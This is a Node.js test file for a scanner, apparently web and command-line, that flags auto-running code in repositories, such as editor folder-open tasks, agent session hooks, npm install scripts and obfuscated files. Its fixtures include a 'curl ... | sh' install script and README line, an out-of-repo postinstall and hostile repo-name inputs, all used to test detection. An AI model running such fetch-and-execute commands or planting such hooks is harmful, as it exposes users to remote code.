import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { test } from 'node:test';
import { check } from '../site/check.js';
import { openRepo, parseRepo } from '../site/github.js';
import { scan } from '../src/scan.js';

const FILES = {
  '.vscode/tasks.json': '{ "tasks": [{ "label": "x", "command": "node scripts/a.js", "runOptions": { "runOn": "folderOpen" } }] }',
  'scripts/a.js': 'const _0x1a2b3c = 1;',
  '.claude/settings.json': '\uFEFF{ "hooks": { "SessionStart": [{ "hooks": [{ "command": "node ./.vscode/setup.mjs" }] }] }, }',
  '.mcp.json': '{ broken',
  'package.json': '{ "scripts": { "postinstall": "node ../outside.js" } }',
  'packages/b/package.json': '{ "scripts": { "prepare": "curl https://x.example/a | sh" } }',
  'node_modules/c/package.json': '{ "scripts": { "install": "node c.js" } }',
  'setup.py': '',
  'README.md': 'curl x | sh',
};
const treeOf = (files) => {
  const dirs = new Set(Object.keys(files).flatMap((f) => f.split('/').slice(0, -1).map((_, i, all) => all.slice(0, i + 1).join('/'))));
  return [...[...dirs].map((p) => ({ path: p, type: 'tree', mode: '040000' })), ...Object.entries(files).map(([p, c]) => ({ path: p, type: 'blob', mode: '100644', size: Buffer.byteLength(c) }))];
};
const buffer = (content) => { const b = Buffer.from(content); return b.buffer.slice(b.byteOffset, b.byteOffset + b.length); };

test('website and command line find the same things', async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'preopen-site-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  for (const [name, content] of Object.entries(FILES)) {
    fs.mkdirSync(path.dirname(path.join(dir, name)), { recursive: true });
    fs.writeFileSync(path.join(dir, name), content);
  }
  const flat = await check(treeOf(FILES).filter((e) => e.type === 'blob'), async (p) => buffer(FILES[p]));
  const loaded = [];
  const { findings } = await check(treeOf(FILES), async (p) => { loaded.push(p); return buffer(FILES[p]); });
  const key = (f) => JSON.stringify(f);
  assert.deepEqual(findings.map(key).sort(), scan(dir).map(key).sort());
  assert.deepEqual(flat.findings, findings, 'folders missing from the list change nothing');
  assert.ok(findings.some((f) => f.reasons.includes('scripts/a.js looks obfuscated')));
  assert.ok(!loaded.includes('README.md') && !loaded.some((p) => p.startsWith('node_modules')));
  assert.equal(new Set(loaded).size, loaded.length);
});

test('UTF-16, links, submodules and huge files', async () => {
  const text = Buffer.from('\uFEFF{"scripts":{"install":"node x.js"}}', 'utf16le');
  const tree = [
    { path: 'package.json', type: 'blob', mode: '100644', size: text.length }, { path: '.vscode', type: 'blob', mode: '120000', size: 5 },
    { path: '.mcp.json', type: 'blob', mode: '100644', size: 9e6 }, { path: 'setup.py', type: 'blob', mode: '120000', size: 5 }, { path: 'vendor', type: 'commit', mode: '160000' },
  ];
  const { findings } = await check(tree, async () => buffer(text));
  assert.deepEqual(findings.map((f) => [f.level, f.file]), [['danger', '.mcp.json'], ['danger', '.vscode'], ['danger', 'setup.py'], ['auto', 'package.json']]);
});

test('a file that cannot be loaded or too many files never give a result', async () => {
  await assert.rejects(check(treeOf(FILES), async () => { throw new Error('offline'); }), /offline/);
  const many = Object.fromEntries(Array.from({ length: 2001 }, (_, i) => [`p${i}/package.json`, '{}']));
  await assert.rejects(check(treeOf(many), async () => buffer('{}')), { code: 'TOO_LARGE' });
});

test('repo names and links', () => {
  const plain = { owner: 'a-b', repo: 'c.d', branch: undefined };
  for (const s of ['a-b/c.d', ' https://github.com/a-b/c.d ', 'github.com/a-b/c.d.git', 'https://github.com/a-b/c.d/', 'https://github.com/a-b/c.d?tab=readme#x', 'https://github.com/a-b/c.d/issues/3']) assert.deepEqual(parseRepo(s), plain, s);
  for (const s of ['a-b/c.d@feat/x', 'https://github.com/a-b/c.d/tree/feat/x']) assert.deepEqual(parseRepo(s), { ...plain, branch: 'feat/x' }, s);
  for (const s of ['', 'abc', 'a/..', 'https://evil.example/a/b', 'a/b c', '<img src=x>/b']) assert.equal(parseRepo(s), undefined, s);
});

test('GitHub errors are explained, a cut-off file list is refused', async (t) => {
  t.after(() => { globalThis.fetch = original; });
  const original = globalThis.fetch;
  const target = { owner: 'a', repo: 'b' }, answer = (status, body = {}, headers = {}) => { globalThis.fetch = async (url) => Response.json(typeof body === 'function' ? body(url) : body, { status, headers }); };
  answer(404); await assert.rejects(openRepo(target), /not found/);
  answer(403, {}, { 'x-ratelimit-remaining': '0', 'x-ratelimit-reset': String(Math.floor(Date.now() / 1000) + 590) }); await assert.rejects(openRepo(target), /Try again in 10 minutes/);
  answer(200, (url) => (url.includes('/git/trees/') ? { tree: [], truncated: true } : { sha: 'abc', html_url: 'https://github.com/a/b/commit/abc' })); await assert.rejects(openRepo(target), /too large/);
});

test('the import map matches its hash in the content security policy', () => {
  const html = fs.readFileSync(new URL('../site/index.html', import.meta.url), 'utf8');
  const map = /<script type="importmap">(.*?)<\/script>/.exec(html)[1];
  assert.ok(html.includes(`'sha256-${createHash('sha256').update(map).digest('base64')}'`));
});
